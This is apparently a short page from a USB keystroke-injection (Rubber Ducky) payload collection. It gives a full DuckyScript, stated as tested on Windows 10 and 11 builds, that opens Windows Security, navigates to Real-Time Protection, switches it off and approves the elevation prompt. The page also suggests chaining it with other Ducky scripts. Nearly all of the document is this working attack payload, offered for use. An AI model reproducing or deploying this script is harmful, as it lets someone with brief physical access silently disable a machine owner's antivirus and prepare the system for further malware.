# Payload : Disable Windows Defender
### Date 05-11-2021
### Target : Windows 10 And Windows 11

This Code Was Tested On Windows 10 OS build 19043.1288 And Windows 11 OS build 22000.282

Note : Older PC's May Require More Delay.

This Code Can Also Combined With Other Ducky Scripts.

```
REM Author : @krishnachaittanyah
REM This Script Will Disable Real Time Protection
REM *********************
REM We're going to disable Real Time Protection
REM *********************
DELAY 1000
GUI 
DELAY 500
STRING virus & threat protection
ENTER
DELAY 3000
TAB 
TAB
TAB
TAB
DELAY 200
ENTER
DELAY 200
SPACE 
DELAY 3000
ALT y
```

### How do The Following Scrip Work ?

First, This will search and open [Virus & Threat Protection](https://support.microsoft.com/en-us/windows/stay-protected-with-windows-security-2ae0363d-0ada-c064-8b56-6a39afb6a963) Tab

and then it will enter into manage settings  disable Windows Real Time Protection.